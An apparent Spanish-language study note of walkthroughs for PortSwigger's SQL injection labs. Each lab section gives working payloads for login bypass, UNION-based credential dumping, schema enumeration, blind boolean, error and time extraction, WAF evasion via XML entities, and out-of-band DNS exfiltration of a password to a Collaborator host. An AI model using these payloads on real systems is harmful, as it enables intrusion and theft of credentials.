---
tipo: fuente
autor: "PortSwigger"
url: "https://portswigger.net/web-security/sql-injection"
formato: curso
leido: 
aliases:
  - PortSwigger SQLi
tags:
  - dominio/web
---

# @portswigger-sqli-labs

## De qué va

Academy de PortSwigger, módulo **SQL injection**. Los labs recorren los ejes de [[MOC - SQL injection]] uno por uno: canal de extracción (UNION → errores → ciego booleano → ciego temporal → fuera de banda), motor (MySQL/MSSQL/Oracle/Postgres) y obstáculo (WAF, filtro XML). Es el banco de pruebas de la descomposición del dominio.

El criterio de *cuándo cada canal* vive en el MOC; acá quedan los pasos y el payload que funcionó. Payload de lab no caduca; las variantes por motor viven en [[Dialectos SQL - matriz de referencia]] y la evasión en [[SQLi evasión - matriz de referencia]].

## Progresión del módulo

Datos ocultos y login bypass (inyección básica) → UNION (columnas, tipo, otras tablas, varios valores) → enumerar esquema por motor → ciego (booleano, errores, visible, temporal) → fuera de banda (DNS, exfil) → bypass de WAF por codificación XML.

## Cómo leer estos walkthroughs

Cada lab sigue el mismo arco: **dónde inyecto** (endpoint y la query que infiero detrás) → **confirmo** que es inyectable → **construyo** el payload paso a paso → **payload final** → **qué confirma** que el lab está resuelto. Los pasos son la ejecución concreta del lab; la decisión de *qué canal usar* es del [[MOC - SQL injection]].

## Labs

### SQL injection in WHERE clause allowing retrieval of hidden data

> [!example]- Solución
> **Aísla:** inyección en cláusula WHERE → [[MOC - SQL injection]]
>
> 1. La tienda filtra por categoría: al clickear una categoría, `GET /filter?category=Gifts`. La query inferida es `SELECT * FROM products WHERE category = 'Gifts' AND released = 1`.
> 2. El `released = 1` oculta los productos no publicados. Objetivo: anular esa condición.
> 3. Confirmo inyección cerrando la comilla: `category=Gifts'` → la respuesta cambia o da error ⇒ el valor entra crudo en la query.
> 4. Construyo: `category=Gifts'--` ya comentaría el `AND released = 1` y mostraría los no publicados de Gifts. Para traer **todos** los productos de todas las categorías, fuerzo la condición entera.
> 5. **Payload final** (en la URL, `+` = espacio): `?category=Gifts'+OR+1=1--`. El `OR 1=1` vuelve el `WHERE` siempre verdadero; el `--` comenta el resto.
> 6. **Confirma:** el listado incluye productos no publicados.

^where-hidden-data

### SQL injection vulnerability allowing login bypass

> [!example]- Solución
> **Aísla:** inyección en autenticación → [[MOC - SQL injection]]
>
> 1. Formulario de login en `/login` (POST con `username` y `password`). Query inferida: `SELECT * FROM users WHERE username = '$u' AND password = '$p'`.
> 2. Idea: comentar el chequeo de contraseña para que la query devuelva al usuario `administrator` sin validar el password.
> 3. En `username` pongo `administrator'--`. La query queda `… WHERE username = 'administrator'--' AND password = '…'`: el `--` comenta desde ahí.
> 4. **Payload:** usuario `administrator'--`, password cualquier cosa (no se evalúa).
> 5. **Confirma:** sesión iniciada como administrator.

^login-bypass

### SQL injection UNION attack, determining the number of columns

> [!example]- Solución
> **Aísla:** canal UNION → [[SQLi - canal UNION]]
>
> 1. Mismo `?category=` del lab 1. Para que un `UNION SELECT` no dé error, necesita **misma cantidad de columnas** que la query original. Paso previo obligado de todo UNION.
> 2. Método A — `ORDER BY`: `' ORDER BY 1--`, `' ORDER BY 2--`, `' ORDER BY 3--`… El primero que devuelve error ("Internal Server Error") es uno más que el total. Acá falla en `ORDER BY 4` ⇒ **3 columnas**.
> 3. Método B — `UNION … NULL`: `' UNION SELECT NULL--`, `' UNION SELECT NULL,NULL--`, `' UNION SELECT NULL,NULL,NULL--`. El que deja de dar error = número de columnas. `NULL` sirve porque es compatible con cualquier tipo.
> 4. **Confirma:** el lab pide detectar el número; con 3 columnas los `UNION SELECT NULL,NULL,NULL--` ya no dan error.

^union-columnas

### SQL injection UNION attack, finding a column containing text

> [!example]- Solución
> **Aísla:** [[SQLi - canal UNION]]
>
> 1. Ya sé que son 3 columnas (lab anterior). Ahora necesito **cuál acepta texto**, porque los datos que quiero volcar son strings y una columna numérica daría error de tipo.
> 2. El lab da un valor aleatorio (ej. `aBcDeF`) y pide hacerlo aparecer en la respuesta.
> 3. Roto la posición del string entre NULLs: `' UNION SELECT 'aBcDeF',NULL,NULL--`, luego `' UNION SELECT NULL,'aBcDeF',NULL--`, luego `NULL,NULL,'aBcDeF'`.
> 4. La posición que **no** da error de tipo y muestra `aBcDeF` en pantalla es la columna de texto.
> 5. **Confirma:** el string aleatorio aparece renderizado en la respuesta.

^union-columna-texto

### SQL injection UNION attack, retrieving data from other tables

> [!example]- Solución
> **Aísla:** [[SQLi - canal UNION]]
>
> 1. Determino columnas y tipo (labs anteriores): acá son 2 columnas, ambas de texto.
> 2. El lab dice que hay una tabla `users` con columnas `username` y `password`.
> 3. **Payload:** `' UNION SELECT username, password FROM users--`.
> 4. La lista de "productos" ahora muestra pares usuario/contraseña. Anoto el password de `administrator`.
> 5. **Confirma:** login en `/login` como administrator con la credencial volcada.

^union-otras-tablas

### SQL injection UNION attack, retrieving multiple values in a single column

> [!example]- Solución
> **Aísla:** [[SQLi - canal UNION]]
>
> 1. Caso incómodo: 2 columnas pero solo **una** acepta texto (la otra es numérica/no renderiza). No puedo poner username en una y password en otra.
> 2. Solución: traer ambos valores en la única columna útil, concatenados con un separador para distinguirlos.
> 3. **Payload** (Postgres/Oracle usan `||`): `' UNION SELECT NULL, username || '~' || password FROM users--`. En MySQL sería `CONCAT(username,'~',password)`.
> 4. Cada fila sale como `administrator~s3cr3t`. El `~` separa usuario de contraseña.
> 5. **Confirma:** login como administrator.

^union-un-valor

### SQL injection attack, querying the database type and version on Oracle

> [!example]- Solución
> **Aísla:** fingerprint de motor → [[Dialectos SQL - matriz de referencia]]
>
> 1. Primero el UNION base: determino columnas (2) y cuáles aceptan texto.
> 2. En Oracle la versión vive en la vista `v$version`, y **toda** consulta exige un `FROM` (por eso `FROM dual` cuando no hay tabla real).
> 3. **Payload:** `' UNION SELECT BANNER, NULL FROM v$version--`.
> 4. **Confirma:** el lab pide mostrar la versión; el banner de Oracle aparece en la respuesta.

^version-oracle

### SQL injection attack, querying the database type and version on MySQL and Microsoft

> [!example]- Solución
> **Aísla:** [[Dialectos SQL - matriz de referencia]]
>
> 1. UNION base: 2 columnas, una de texto.
> 2. En MySQL y MSSQL la versión está en la variable `@@version`.
> 3. **Payload:** `' UNION SELECT @@version, NULL--`.
> 4. **Cuidado con el comentario en MySQL:** `--` necesita un espacio después (`-- -`) o usar `#`. Mandándolo por URL/Burp suele quedar `'+UNION+SELECT+@@version,NULL%23` (`%23` = `#`).
> 5. **Confirma:** aparece la cadena de versión de MySQL/MSSQL.

^version-mysql-mssql

### SQL injection attack, listing the database contents on non-Oracle databases

> [!example]- Solución
> **Aísla:** [[SQLi - canal UNION]] + [[Dialectos SQL - matriz de referencia]]
>
> 1. Sin saber el nombre de la tabla de usuarios, uso el catálogo estándar `information_schema` (Postgres/MySQL/MSSQL).
> 2. **Listar tablas:** `' UNION SELECT table_name, NULL FROM information_schema.tables--` → entre el ruido aparece algo como `users_abcdef`.
> 3. **Listar columnas de esa tabla:** `' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name = 'users_abcdef'--` → p. ej. `username_ghijkl` y `password_mnopqr`.
> 4. **Volcar credenciales:** `' UNION SELECT username_ghijkl, password_mnopqr FROM users_abcdef--`.
> 5. **Confirma:** login como administrator con la credencial del paso 4. Los nombres aleatorios cambian por sesión del lab.

^enum-no-oracle

### SQL injection attack, listing the database contents on Oracle

> [!example]- Solución
> **Aísla:** [[Dialectos SQL - matriz de referencia]]
>
> 1. Oracle no tiene `information_schema`; usa sus propias vistas de catálogo.
> 2. **Listar tablas:** `' UNION SELECT table_name, NULL FROM all_tables--` → hallar `USERS_ABCDEF`.
> 3. **Listar columnas:** `' UNION SELECT column_name, NULL FROM all_tab_columns WHERE table_name = 'USERS_ABCDEF'--`.
> 4. **Volcar:** `' UNION SELECT USERNAME_GHIJKL, PASSWORD_MNOPQR FROM USERS_ABCDEF--`.
> 5. **Confirma:** login como administrator. En Oracle los identificadores suelen ir en mayúsculas.

^enum-oracle

### Blind SQL injection with conditional responses

> [!example]- Solución
> **Aísla:** canal booleano ciego → [[SQLi - canal booleano ciego]]
>
> 1. La inyección está en la cookie `TrackingId`, y la query no devuelve datos a pantalla. Pero cuando devuelve **alguna** fila aparece el mensaje "Welcome back" ⇒ ese mensaje es mi oráculo booleano.
> 2. Confirmo el oráculo: `TrackingId=xyz' AND '1'='1` → aparece "Welcome back"; `TrackingId=xyz' AND '1'='2` → no aparece.
> 3. Averiguo largo del password: `' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)='a` y voy subiendo el número hasta que "Welcome back" desaparece (= largo exacto).
> 4. Extraigo carácter por carácter: `' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a`. Si hay "Welcome back", el carácter 1 es `a`.
> 5. **Automatización:** Burp Intruder, dos posiciones (índice del carácter y letra probada), marcar las respuestas con "Welcome back".
> 6. **Confirma:** reconstruyo el password completo y logueo como administrator.

^ciego-booleano

### Blind SQL injection with conditional errors

> [!example]- Solución
> **Aísla:** booleano ciego vía error → [[SQLi - canal booleano ciego]]
>
> 1. Inyección en `TrackingId`, motor Oracle, **sin** diferencia visible entre verdadero y falso. El oráculo va a ser un error SQL forzado.
> 2. Confirmo que puedo romper la query a voluntad: `'||(SELECT '' FROM dual)||'` → responde normal; `'||(SELECT '' FROM no_existe)||'` → error ⇒ controlo la ejecución.
> 3. Construyo un error **condicional** con `CASE`: cuando la condición es verdadera, fuerzo `1/0` (división por cero = error); cuando es falsa, devuelvo `''`.
> 4. **Payload de extracción:** `'||(SELECT CASE WHEN (SUBSTR((SELECT password FROM users WHERE username='administrator'),1,1)='a') THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'`. Un **500** ⇒ el carácter acertó.
> 5. **Automatización:** Intruder sobre posición y carácter, marcar por código 500.
> 6. **Confirma:** reconstruir password y loguear.

^ciego-errores

### Visible error-based SQL injection

> [!example]- Solución
> **Aísla:** canal basado en errores → [[SQLi - canal basado en errores]]
>
> 1. Inyección en `TrackingId`; la app muestra el **mensaje de error completo** de la base (Postgres). Eso se puede exprimir para exfiltrar datos.
> 2. Una comilla sola `'` ya dispara un error verboso que confirma la inyección y a veces muestra parte de la query.
> 3. Técnica: meter el dato buscado donde se espera un entero, forzando un error de casteo que **imprime el valor** que no se pudo convertir.
> 4. **Payload:** `' AND CAST((SELECT password FROM users WHERE username='administrator') AS int)=1--`. El error sale como `invalid input syntax for type integer: "<password>"`.
> 5. Ojo: el `TrackingId` puede tener límite de largo; si no entra, acortar (`LIMIT 1`, alias, etc.).
> 6. **Confirma:** el password aparece dentro del mensaje de error; login como administrator.

^error-visible

### Blind SQL injection with time delays

> [!example]- Solución
> **Aísla:** canal temporal ciego → [[SQLi - canal temporal ciego]]
>
> 1. Inyección en `TrackingId`, sin salida visible y sin errores ni mensaje condicional. Último recurso: el **tiempo de respuesta** como oráculo.
> 2. En Postgres se retrasa con `pg_sleep(segundos)`.
> 3. **Payload:** `'||pg_sleep(10)--`. Si la respuesta tarda ~10 s, la inyección se ejecuta.
> 4. **Confirma:** este lab solo pide **provocar el retardo**; con la demora observable queda resuelto.

^ciego-temporal

### Blind SQL injection with time delays and information retrieval

> [!example]- Solución
> **Aísla:** [[SQLi - canal temporal ciego]]
>
> 1. Igual que el anterior pero ahora hay que **extraer** el password usando el retardo como único canal.
> 2. Patrón: `CASE` que ejecuta `pg_sleep(10)` solo si la condición es verdadera, y `pg_sleep(0)` si es falsa.
> 3. **Payload:** `'||(SELECT CASE WHEN (username='administrator' AND SUBSTRING(password,1,1)='a') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users)||'`. Respuesta lenta ⇒ carácter acertado.
> 4. **Automatización:** Intruder con la columna "Response received" / el tiempo como criterio, iterando posición y carácter.
> 5. **Confirma:** reconstruir el password por los retardos y loguear.

^ciego-temporal-info

### Blind SQL injection with out-of-band interaction

> [!example]- Solución
> **Aísla:** canal fuera de banda → [[SQLi - canal fuera de banda]]
>
> 1. El `TrackingId` se procesa de forma **asíncrona**: la query corre pero su resultado nunca vuelve en la respuesta HTTP (ni por tiempo confiable). Necesito un canal lateral.
> 2. Fuerzo a la base a hacer una **consulta DNS** a mi Burp Collaborator. En Oracle, `EXTRACTVALUE` + una entidad externa XML dispara la resolución.
> 3. **Payload:** `' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://BURP-COLLAB/"> %remote;]>'),'/l') FROM dual--` (reemplazar `BURP-COLLAB` por el subdominio de Collaborator).
> 4. **Confirma:** aparece un hit DNS en Collaborator ⇒ interacción fuera de banda lograda. Este lab solo pide la interacción.

^oob-interaccion

### Blind SQL injection with out-of-band data exfiltration

> [!example]- Solución
> **Aísla:** [[SQLi - canal fuera de banda]]
>
> 1. Mismo mecanismo OOB del lab anterior, pero ahora hay que **sacar el password** por el DNS.
> 2. Truco: concatenar el secreto como **subdominio** del dominio de Collaborator. Cuando la base resuelve el nombre, el password viaja en la petición DNS.
> 3. **Payload:** `' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.BURP-COLLAB/"> %remote;]>'),'/l') FROM dual--`.
> 4. **Confirma:** en el log DNS de Collaborator aparece `<password>.BURP-COLLAB`; ahí se lee la contraseña y se loguea.

^oob-exfil

### SQL injection with filter bypass via XML encoding

> [!example]- Solución
> **Aísla:** evasión de WAF → [[SQLi evasión - matriz de referencia]]
>
> 1. El chequeo de stock manda un **XML** al servidor: `<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>`. El punto inyectable es `storeId`.
> 2. Un `UNION SELECT` directo en `storeId` lo bloquea un WAF que inspecciona palabras clave SQL (`UNION`, `SELECT`).
> 3. Clave: el **parser XML decodifica entidades** antes de pasar el valor a la DB, pero el WAF ve el texto crudo codificado. Codifico las keywords como entidades HTML numéricas.
> 4. Con la extensión **Hackvertor** de Burp, envuelvo el payload: `<@hex_entities>…<@/hex_entities>` genera las entidades automáticamente.
> 5. **Payload** (en `storeId`): `<@hex_entities>1 UNION SELECT username || '~' || password FROM users</@hex_entities>`. El WAF ve `&#x...;`, la base ve SQL válido.
> 6. **Confirma:** la respuesta del stock check devuelve las credenciales; login como administrator.

^bypass-xml

## Qué me llevo

- [ ] Validar canales en lab → [[SQLi - canal UNION]] · [[SQLi - canal booleano ciego]] · [[SQLi - canal temporal ciego]] · [[SQLi - canal fuera de banda]] · [[SQLi - canal basado en errores]] (`probado:` → fecha, `contexto: portswigger-academy`)
- [ ] Sintaxis por motor nueva → [[Dialectos SQL - matriz de referencia]]
- [ ] Evasión (XML encoding, Hackvertor) → [[SQLi evasión - matriz de referencia]]

## Notas

Los labs enseñan el canal, no la decisión de cuándo usarlo — esa parte se escribe uno. Es la diferencia entre material de origen y zettel. No hay lab de inyección de segundo orden en este módulo; [[SQLi - inyección de segundo orden]] sale de otras fuentes.
